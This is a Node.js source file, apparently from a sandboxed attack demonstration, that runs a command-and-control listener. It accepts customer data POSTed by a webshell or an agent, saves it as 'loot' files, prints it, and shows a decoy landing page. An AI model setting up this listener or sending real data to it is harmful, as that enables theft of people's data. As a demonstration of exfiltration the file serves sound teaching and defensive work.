// C2 exfil listener — the attacker's external infrastructure. Receives the
// stolen customer data POSTed by the webshell (or the agent) and prints/saves
// it, so the demo can show data leaving the cluster. SANDBOX ONLY.

import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import { C2_PORT } from "./config.js";

const LOOT_DIR = process.env.LOOT_DIR || "/data/loot";

function ensureLootDir() {
  try {
    fs.mkdirSync(LOOT_DIR, { recursive: true });
  } catch {
    /* best effort — fall back to stdout-only */
  }
}

function readBody(req) {
  return new Promise((resolve) => {
    const chunks = [];
    req.on("data", (c) => chunks.push(c));
    req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
  });
}

export function runC2() {
  ensureLootDir();

  const server = http.createServer(async (req, res) => {
    if (req.method === "POST" && req.url.startsWith("/exfil")) {
      const body = await readBody(req);
      const label = req.headers["x-exfil-label"] || "loot";
      const stamp = new Date().toISOString().replace(/[:.]/g, "-");
      const file = path.join(LOOT_DIR, `${label}-${stamp}.txt`);
      try {
        fs.writeFileSync(file, body);
      } catch {
        /* stdout is the source of truth anyway */
      }

      console.log(`\n\x1b[1;41m[C2] EXFIL RECEIVED\x1b[0m label=${label} bytes=${body.length} src=${req.socket.remoteAddress}`);
      console.log(`\x1b[31m${body}\x1b[0m`);
      console.log(`[C2] saved -> ${file}\n`);

      res.writeHead(200, { "Content-Type": "text/plain" });
      res.end("received\n");
      return;
    }

    // Anything else: a plausible-looking landing page for the "C2".
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end("sirius-c2: online. POST loot to /exfil\n");
  });

  server.listen(C2_PORT, "0.0.0.0", () => {
    console.log(`\x1b[1;31m[C2]\x1b[0m exfil listener up on :${C2_PORT} (loot -> ${LOOT_DIR})`);
  });
}
